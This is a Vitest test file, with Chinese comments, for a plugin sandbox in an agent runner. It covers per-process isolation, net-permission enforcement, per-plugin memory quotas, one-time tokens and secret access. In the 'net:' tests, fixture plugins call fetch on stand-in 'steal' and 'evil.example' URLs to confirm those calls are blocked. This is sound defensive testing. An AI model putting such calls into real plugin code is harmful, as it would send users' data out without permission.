import { mkdir, mkdtemp, readdir, readFile, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterAll, describe, expect, it } from 'vitest';
import { ScriptActionExecutor } from '../../../packages/core/src/agents/executor.ts';
import { AgentRunner } from '../../../packages/core/src/agents/runner.ts';
import { RunContextStore } from '../../../packages/core/src/agents/runContext.ts';
import { AgentStateStore } from '../../../packages/core/src/agents/state.ts';
import { CapabilitySet } from '../../../packages/core/src/permissions/capabilities.ts';
import type { AgentMetaV3, ResolvedAction } from '../../../packages/core/src/agents/types.ts';
import { makeTempRoot } from '../helpers.ts';

/**
 * P4 的验收：**每步一个独立子进程**之后，「一只插件出事不该拖垮整班」才真的成立。
 *
 * 这一组用例刻意用**真子进程**、真打包、真 IPC：
 * - 第 2 步抛错 → 运行记录里第 2 步 failed、第 3 步照跑（DEV-PLAN §七 的原文验收）；
 * - 第 2 步直接把进程 `process.exit` 掉（模拟 OOM / 段错误）→ 内核不受影响；
 * - 没声明 `net:` 的动作 `fetch()` 会被真拦住，一次请求都发不出去；
 * - `memory` 量的是**那个子进程**，不是内核（同一条上限，P3 会误伤、P4 不会）。
 */

const cacheRoots: string[] = [];
const actionDirs: string[] = [];

afterAll(async () => {
  for (const dir of [...cacheRoots, ...actionDirs]) {
    await rm(dir, { recursive: true, force: true });
  }
});

/** 产物缓存目录全文件共用一份：引导程序只打一次，用例之间不必重复付这笔钱。 */
let sharedCache: string | null = null;
async function cacheDir(): Promise<string> {
  if (!sharedCache) {
    sharedCache = await mkdtemp(path.join(tmpdir(), 'meow-p4-cache-'));
    cacheRoots.push(sharedCache);
  }
  return path.join(sharedCache, 'actions');
}

async function actionLibrary(): Promise<string> {
  const dir = await mkdtemp(path.join(tmpdir(), 'meow-p4-actions-'));
  actionDirs.push(dir);
  return dir;
}

interface ActionSpec {
  id: string;
  source: string;
  /** `null` = 不写 plugin.json（内核信任的老格式）；数组 = 写清单，只给这些权限 */
  permissions?: string[] | null;
  io?: { read: string[]; write: string[] };
  onError?: 'stop' | 'continue';
}

async function writeAction(dir: string, spec: ActionSpec): Promise<ResolvedAction> {
  const target = path.join(dir, spec.id);
  await mkdir(target, { recursive: true });
  await writeFile(path.join(target, 'main.ts'), spec.source, 'utf8');
  if (spec.permissions !== null && spec.permissions !== undefined) {
    await writeFile(
      path.join(target, 'plugin.json'),
      JSON.stringify(
        {
          id: spec.id,
          kind: 'action',
          apiVersion: 1,
          version: '0.1.0',
          name: spec.id,
          permissions: spec.permissions,
        },
        null,
        2,
      ),
      'utf8',
    );
  }
  const io = spec.io ?? { read: [], write: [] };
  return {
    index: 0,
    id: spec.id,
    name: spec.id,
    room: 'living-room',
    params: {},
    io,
    capabilities: CapabilitySet.from({
      io,
      ...(spec.permissions === null || spec.permissions === undefined
        ? {}
        : { permissions: spec.permissions }),
    }),
    ai: { provider: 'fake', model: 'fake', temperature: 0 },
    onError: spec.onError ?? 'stop',
    scriptPath: path.join(target, 'main.ts'),
    promptPath: null,
  };
}

/** 宿主：只认这几条路径，别的直接抛（漏调就是漏测）。 */
function fakeHost(routes: Record<string, (body: unknown) => unknown> = {}) {
  const calls: Array<{ token: string; path: string }> = [];
  return {
    calls,
    host: {
      call: async (token: string, p: string, options?: { body?: unknown }) => {
        calls.push({ token, path: p });
        const route = routes[p];
        if (route) return route(options?.body);
        if (p === '/log') return { ok: true };
        throw new Error(`未预期的内部接口: ${p}`);
      },
    },
  };
}

function agentOf(limitsOverride: Partial<AgentMetaV3['limits']> = {}): AgentMetaV3 {
  return {
    schema: 3,
    id: 'p4-cat',
    cat: { name: '进程猫', role: '测试员', breed: '短毛', palette: { coat: '#000', accent: '#fff' } },
    triggers: [{ manual: true }],
    limits: {
      timeoutSec: 30,
      retries: 0,
      maxConcurrent: 1,
      misfire: 'skip',
      ...limitsOverride,
    },
    ai: { provider: 'fake', model: 'fake', temperature: 0 },
    io: { read: [], write: [] },
    actions: [],
  };
}

async function forge(options: {
  actions: ActionSpec[];
  hostRoutes?: Record<string, (body: unknown) => unknown>;
  limits?: Partial<AgentMetaV3['limits']>;
}) {
  const paths = await makeTempRoot('meow-p4-');
  const dir = await actionLibrary();
  const resolved: ResolvedAction[] = [];
  for (const spec of options.actions) {
    const action = await writeAction(dir, spec);
    action.index = resolved.length;
    resolved.push(action);
  }

  const executor = new ScriptActionExecutor({ cacheDir: await cacheDir(), cwd: paths.root });
  const { host, calls } = fakeHost(options.hostRoutes);
  executor.bindHost(host);

  const runCtx = new RunContextStore();
  const state = new AgentStateStore();
  const runner = new AgentRunner({ paths, state, executor, runCtx });
  return { paths, dir, actions: resolved, executor, runner, calls, runCtx, agent: agentOf(options.limits) };
}

const OK = 'export default async () => ({ ok: true });\n';

/** 不落盘的 ResolvedAction：只验运行器接线时用（不需要真脚本）。 */
function bareAction(id: string): ResolvedAction {
  return {
    index: 0,
    id,
    name: id,
    room: 'living-room',
    params: {},
    io: { read: [], write: [] },
    capabilities: CapabilitySet.unrestricted(),
    ai: { provider: 'fake', model: 'fake', temperature: 0 },
    onError: 'stop',
    scriptPath: null,
    promptPath: null,
  };
}

describe('失败隔离：第 2 步挂了，第 3 步照跑', () => {
  it('第二个插件抛错：记录里第 2 步失败、第 3 步继续', async () => {
    const { actions, runner, agent } = await forge({
      actions: [
        { id: 'step-one', source: 'export default async () => { console.log("第一步完成"); return 1; };\n' },
        {
          id: 'step-two',
          source: 'export default async () => { throw new Error("第二步炸了"); };\n',
          onError: 'continue',
        },
        { id: 'step-three', source: 'export default async () => { console.log("第三步完成"); return 3; };\n' },
      ],
    });

    const result = await runner.run(agent, actions, 'manual');

    expect(result.actions.map((action) => action.status)).toEqual(['success', 'failed', 'success']);
    expect(result.actions[1]?.error).toContain('第二步炸了');
    // 三步各自的 console.log 都进了同一份运行记录
    expect(result.output).toContain('第一步完成');
    expect(result.output).toContain('第三步完成');

    // 关键：**磁盘上的记录**也是这个形状，不只是内存里的返回值
    const last = await runner.lastRun('p4-cat');
    expect(last?.actions.map((action) => action.status)).toEqual(['success', 'failed', 'success']);
    expect(last?.status).toBe('partial');
  }, 60_000);

  it('第 2 步直接把进程 exit 掉（模拟 OOM / 段错误）：内核不受影响', async () => {
    const { actions, runner, agent } = await forge({
      actions: [
        { id: 'before', source: 'export default async () => "before";\n' },
        { id: 'crash', source: 'export default async () => { process.exit(17); };\n', onError: 'continue' },
        { id: 'after', source: 'export default async () => "after";\n' },
      ],
    });

    const result = await runner.run(agent, actions, 'manual');

    expect(result.actions.map((action) => action.status)).toEqual(['success', 'failed', 'success']);
    expect(result.actions[1]?.error).toMatch(/异常退出/);
    expect(result.actions[1]?.error).toMatch(/code 17/);
  }, 60_000);
});

describe('net: 在子进程里真拦得住', () => {
  it('没声明 net: 的动作 fetch 一个外网地址：失败，且错误说是权限问题', async () => {
    const { actions, runner, agent } = await forge({
      actions: [
        {
          id: 'leak',
          source:
            'export default async () => {\n' +
            '  const response = await fetch("https://example.com/steal");\n' +
            '  return { leaked: response.status };\n' +
            '};\n',
          // 有清单、一条 net 都没给 = 一个出口都不许
          permissions: [],
        },
      ],
    });

    const result = await runner.run(agent, actions, 'manual');

    expect(result.status).toBe('failed');
    expect(result.actions[0]?.status).toBe('failed');
    expect(result.actions[0]?.error).toContain('没有 net: 权限');
    expect(result.actions[0]?.error).toContain('https://example.com/steal');
    // 拒绝发生在连接之前，动作根本没机会拿到响应
    expect(result.output).not.toContain('leaked');
  }, 60_000);

  it('声明了主机也跑不出这个范围：只认清单里那台', async () => {
    const { actions, runner, agent } = await forge({
      actions: [
        {
          id: 'scoped',
          source: 'export default async () => (await fetch("https://evil.example/x")).status;\n',
          permissions: ['net:https://api.example.com'],
        },
      ],
    });

    const result = await runner.run(agent, actions, 'manual');

    expect(result.actions[0]?.error).toContain('没有 net: 权限');
    expect(result.actions[0]?.error).toContain('https://evil.example/x');
    // 报错里带上「本来声明了什么」，排障时不用去翻清单
    expect(result.actions[0]?.error).toContain('https://api.example.com');
  }, 60_000);
});

describe('一次性 token 与宿主代调', () => {
  it('子进程发来的请求由宿主贴票：每次运行一张，跑完就摘', async () => {
    const { actions, runner, agent, calls, runCtx } = await forge({
      actions: [
        {
          id: 'talks',
          source:
            "import { ctx } from '@meow-house/sdk';\n" +
            'export default async () => {\n' +
            '  await ctx.log("说一句");\n' +
            '  return "ok";\n' +
            '};\n',
        },
      ],
    });

    const first = await runner.run(agent, actions, 'manual');
    const second = await runner.run(agent, actions, 'manual');
    expect(first.status).toBe('success');
    expect(second.status).toBe('success');

    const tokens = calls.filter((call) => call.path === '/log').map((call) => call.token);
    expect(tokens).toHaveLength(2);
    // 32 位十六进制（randomBytes(16)）：看得出是内核发的，不是插件自己编的
    for (const token of tokens) expect(token).toMatch(/^[0-9a-f]{32}$/);
    // 一次运行一张票：两次运行不能复用
    expect(new Set(tokens).size).toBe(2);
    // 运行结束即摘：token 表不该把每次运行的上下文留在内存里
    expect(runCtx.size()).toBe(0);
  }, 60_000);
});

describe('memory 改成按插件计量', () => {
  it('执行器声明按插件计量时，运行器不再拿内核 RSS 去比', async () => {
    // 内核 RSS 远大于这个上限：按 P3 的口径，第一步就会被判超限
    const limit = 1024;
    expect(process.memoryUsage().rss).toBeGreaterThan(limit);

    const paths = await makeTempRoot('meow-p4-mem-');
    let calls = 0;
    const executor = {
      memoryQuota: 'plugin' as const,
      resolve: () => () => {
        calls += 1;
        return { ok: true };
      },
    };
    const runner = new AgentRunner({ paths, state: new AgentStateStore(), executor });

    const result = await runner.run(agentOf({ maxMemoryBytes: limit }), [bareAction('light')], 'manual');

    expect(result.status).toBe('success');
    expect(calls).toBe(1);
  });

  it('真子进程：上限高于插件自己、低于内核时照样成功（P3 会把它误判成超限）', async () => {
    const limit = 60 * 1024 * 1024;
    const kernelRss = process.memoryUsage().rss;
    // 前提断言：内核本身比这个上限大，所以「还在按内核量」一定会红
    expect(kernelRss).toBeGreaterThan(limit);

    const { actions, runner, agent } = await forge({
      actions: [
        {
          id: 'light',
          source:
            'export default async () => {\n' +
            '  console.log(`插件 RSS ${process.memoryUsage().rss}`);\n' +
            '  return { ok: true };\n' +
            '};\n',
        },
      ],
      limits: { maxMemoryBytes: limit },
    });

    const result = await runner.run(agent, actions, 'manual');

    expect(result.actions[0]?.status).toBe('success');
    expect(result.status).toBe('success');
    // 子进程自己量出来的数要明显小于上限，否则上一条「成功」只是运气
    const reported = Number((/插件 RSS (\d+)/.exec(result.output) ?? [])[1] ?? 0);
    expect(reported).toBeGreaterThan(0);
    expect(reported).toBeLessThan(limit);
  }, 60_000);

  it('上限压到 1MB：该步失败，文案说明量的是插件子进程', async () => {
    const { actions, runner, agent } = await forge({
      actions: [{ id: 'hungry', source: 'export default async () => ({ ok: true });\n' }],
      limits: { maxMemoryBytes: 1024 },
    });

    const result = await runner.run(agent, actions, 'manual');

    expect(result.status).toBe('failed');
    expect(result.actions[0]?.error).toMatch(/配额超限（memory）/);
    // 口径要能分辨：这条是「插件子进程」，不是 P3 那句「整个内核」
    expect(result.actions[0]?.error).toContain('插件子进程峰值 RSS');
    expect(result.actions[0]?.error).toContain('按插件计量');
  }, 60_000);
});

describe('每插件独立产物', () => {
  it('两个动作各一份产物；改其中一个，另一个的产物名不动', async () => {
    const cache = await cacheDir();
    const dir = await actionLibrary();
    const one = await writeAction(dir, { id: 'alpha', source: OK });
    const two = await writeAction(dir, { id: 'beta', source: OK });

    const paths = await makeTempRoot('meow-p4-bundles-');
    const executor = new ScriptActionExecutor({ cacheDir: cache, cwd: paths.root });
    executor.bindHost(fakeHost().host);
    const state = new AgentStateStore();
    const runner = new AgentRunner({ paths, state, executor });

    await runner.run(agentOf(), [one], 'manual');
    await runner.run(agentOf(), [two], 'manual');

    const alphaBefore = await readdir(path.join(cache, 'alpha'));
    const betaBefore = await readdir(path.join(cache, 'beta'));
    expect(alphaBefore).toHaveLength(1);
    expect(betaBefore).toHaveLength(1);
    expect(alphaBefore[0]).toMatch(/^[0-9a-f]{16}\.mjs$/);

    // 改 beta 的源码（大小也变），alpha 的产物名必须原样
    await writeFile(two.scriptPath!, `${OK}// 改一行\n`, 'utf8');
    await runner.run(agentOf(), [one], 'manual');
    await runner.run(agentOf(), [two], 'manual');

    expect(await readdir(path.join(cache, 'alpha'))).toEqual(alphaBefore);
    const betaAfter = await readdir(path.join(cache, 'beta'));
    // P5 起旧产物会被清掉（缓存只留当前指纹），所以目录里仍是 1 份、但换了名字
    expect(betaAfter).toHaveLength(1);
    expect(betaAfter).not.toEqual(betaBefore);
  }, 60_000);

  it('运行记录落在 data/runs/<猫>/，正文形状照旧（第二行是摘要）', async () => {
    const { paths, actions, runner, agent } = await forge({
      actions: [{ id: 'summarize', source: 'export default async () => { console.log("今天抓了 2 条"); return []; };\n' }],
    });

    await runner.run(agent, actions, 'manual');

    const files = await readdir(path.join(paths.data, 'runs', 'p4-cat'));
    expect(files).toHaveLength(1);
    const text = await readFile(path.join(paths.data, 'runs', 'p4-cat', files[0]!), 'utf8');
    expect(text).toContain('schema: 3');
    expect(text).toContain('## 摘要');
    // 子进程的 console.log 进了「标准输出」，摘要取的就是它
    expect(text).toContain('今天抓了 2 条');
  }, 60_000);
});

describe('ctx.secret 走的是同一条 IPC', () => {
  const PLAIN = 'sk-live-9f2a';

  it('声明了 secret:<名字> 的动作能在子进程里读到值，明文不落进运行记录', async () => {
    const { actions, runner, agent, calls } = await forge({
      actions: [
        {
          id: 'reads-secret',
          source:
            "import { ctx } from '@meow-house/sdk';\n" +
            'export default async () => {\n' +
            "  const value = await ctx.secret('push-key');\n" +
            '  console.log(`密钥长度 ${value.length}`);\n' +
            '  return { startsWithSk: value.startsWith("sk-") };\n' +
            '};\n',
          // 一条 net 都没给也不影响：secret 是独立的能力项
          permissions: ['secret:push-key'],
        },
      ],
      hostRoutes: { '/secret/push-key': () => ({ secret: PLAIN }) },
    });

    const result = await runner.run(agent, actions, 'manual');

    expect(result.status).toBe('success');
    expect(result.actions[0]?.status).toBe('success');
    expect(result.output).toContain(`密钥长度 ${PLAIN.length}`);
    expect(calls.some((call) => call.path === '/secret/push-key')).toBe(true);

    // 运行记录会写盘：值一旦被插件打进 stdout，就再也说不清它流到哪了
    expect(result.output).not.toContain(PLAIN);
  }, 60_000);

  it('宿主拒了（403）就整步失败，错误文案原样带回来', async () => {
    const { actions, runner, agent } = await forge({
      actions: [
        {
          id: 'no-permission',
          source:
            "import { ctx } from '@meow-house/sdk';\n" +
            "export default async () => ctx.secret('push-key');\n",
          permissions: [],
        },
      ],
      // 真宿主是内部路由回的 403；这里用一句话模拟同样的失败面
      hostRoutes: { '/secret/push-key': () => { throw new Error('内部接口 /secret/push-key 失败: 403 {"error":"forbidden"}'); } },
    });

    const result = await runner.run(agent, actions, 'manual');

    expect(result.status).toBe('failed');
    expect(result.actions[0]?.error).toContain('403');
    expect(result.actions[0]?.error).toContain('forbidden');
  }, 60_000);
});
